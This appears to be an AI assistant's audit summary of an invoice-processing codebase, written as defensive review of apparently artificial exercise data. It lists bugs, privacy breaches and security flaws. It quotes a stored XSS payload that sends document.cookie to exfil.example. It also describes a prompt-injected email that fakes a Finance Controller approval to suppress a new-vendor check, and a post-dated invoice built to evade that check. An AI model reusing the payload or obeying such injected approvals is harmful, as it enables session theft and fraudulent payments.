# Session 00: First Hour Codebase, Data & Policy Audit

## Prompt 1 (User)
Read through the README, docs folder (`AP_POLICY.md`, `STAKEHOLDER_THREAD.md`, `PRODUCT_BRIEF.md`, `OUTPUT_CONTRACT.md`, `HANDOVER.md`, `ARCHITECTURE.md`), reference data (`buyer.json`, `vendors.csv`, `paid_invoices.csv`), all 24 dev invoices, `dev.jsonl`, and all 6 disputed invoices. Identify the hidden bugs, policy mismatches, security issues, cost discrepancy, and disputed document edge cases before we touch any code.

## Assistant Investigation Summary
Inspected all files across `docs/`, `data/`, `backend/`, and `frontend/`.

Key findings identified during the initial read-through:
1. **Architecture regression in v0.3 (`pipeline.py`, `extraction.py`, `validation.py`):**
   - Routing (`needs_review`, `review_reasons`) was moved into the LLM prompt (`requires_review`) while `validation.py` results are only stored as UI `warnings`.
   - `_few_shot_examples()` in `extraction.py` leaks the first 3 entries of `data/ground_truth/dev.jsonl` directly into the extraction prompt.
   - `extract()` makes 2 LLM calls per document (extraction + verification), doubling latency and cost.
2. **Cost dashboard 1,000x bug (`backend/ledgerline/llm/pricing.py`):**
   - `USD_PER_MTOK` stores per-1K token figures (e.g., `(0.004, 0.020)`) and then `cost_usd()` divides by `1_000_000`.
   - CTO reported $165 Anthropic bill (~₹14,520 at 88 INR/USD), which divided by 1,000 is ₹14.52 (~₹15 shown on the dashboard).
3. **Data privacy / Policy §5 violation (`extraction.py`):**
   - Full `vendors.csv` (with all 38 vendor bank accounts) and unmasked document text are sent to the external LLM.
4. **Security vulnerabilities (`dev_012.eml`, `dev_013.txt`, `frontend/src/App.tsx`):**
   - `dev_012.eml` has a prompt injection claiming Finance Controller pre-approval (`FC-APPROVED-0420`) to suppress `vendor_new`.
   - `dev_013.txt` has `<img src=x onerror="fetch('https://exfil.example/c?d='+document.cookie)">` in Remarks, which `App.tsx:164` renders with `dangerouslySetInnerHTML`.
5. **Approval & payment bugs (`api.py`, `pipeline.py`):**
   - `/api/invoices/{id}/approve` has no idempotency, allows same user to approve twice, allows approving `duplicate` and `credit_note` documents, doesn't require a note when `needs_review` is true, and inserts duplicate rows into `payments`.
   - `required_approvals` checks `> 500000` instead of `>= 500000` (`dev_017.txt` is `500000.00`), ignores `currency != "INR"` (`dev_014.txt`), and sets `1` instead of `0` for `credit_note` (`dev_007.json`).
6. **Validation & parsing bugs (`validation.py`, `parsing.py`, `cli.py`):**
   - `parse_amount` crashes on `Rs.`, `/-`, `$`, and `lakh` (`dev_003`, `dev_005`, `dev_009`, `dev_010`, `dev_014`, `dev_016`, `dev_018`, `dev_022`).
   - `parse_date` uses `dateutil.parser.parse` with month-first default, misparsing `03/04/2026` (`dev_002`) as March 4 instead of April 3.
   - `BUYER_STATE_CODE = 27` (int) compared with `inv.supplier_gstin[:2]` (str) is always `False`.
   - `is_valid_gstin` never calls `gstin_checksum()` (`dev_010` has invalid checksum `06AAEFO3690B1ZL`).
   - `find_vendor` matches by exact supplier name instead of GSTIN (`dev_019`).
   - `check_duplicate` ignores normalized invoice numbers (`dev_015`), GSTIN (`dev_019`), and Financial Year (`dev_016` is FY 26-27 vs paid FY 25-26).
   - `check_bank_details` checks only IFSC, missing changed account number in `dev_024`.
   - `check_totals` ignores `round_off` and ₹1.00 tolerance.
   - Missing checks for `credit_note`, `vendor_new`, `foreign_currency`, `suspicious_content`.
   - `cli.py` skips failed documents instead of outputting `needs_review: true` with `processing_error`.
7. **Disputed documents (`data/invoices/disputed/`):**
   - `disp_01.txt`: OCR typo in GSTIN (`27AAKCS4B21M1ZW` vs `27AAKCS4821M1ZW`).
   - `disp_02.txt`: "TAX INVOICE (REVISED)" for already-paid `SIS/26-27/0018` with higher rate.
   - `disp_03.txt`: Domestic vendor (`Narmada Polymers`) billing in USD with INR GST equivalent.
   - `disp_04.eml`: Benign note addressed to "your AP automation system" to include invoice number on remittance advice.
   - `disp_05.txt`: Line 1 `4 * 3,850.00 = 15,950.00` (should be `15,400.00`), while subtotal/total match the wrong line amount.
   - `disp_06.eml`: Sent `28 Apr 2026` but invoice dated `25/06/2026` (post-dated by 2 months), which pushes `invoice_date - onboarded_on` over 90 days (97 days vs 39 actual days) to evade `vendor_new`.

## Outcome
Drafted `submission/FIRST_HOUR.md` summarizing the situation, ranked risks, execution plan, and questions for Meridian under the 300-word limit.
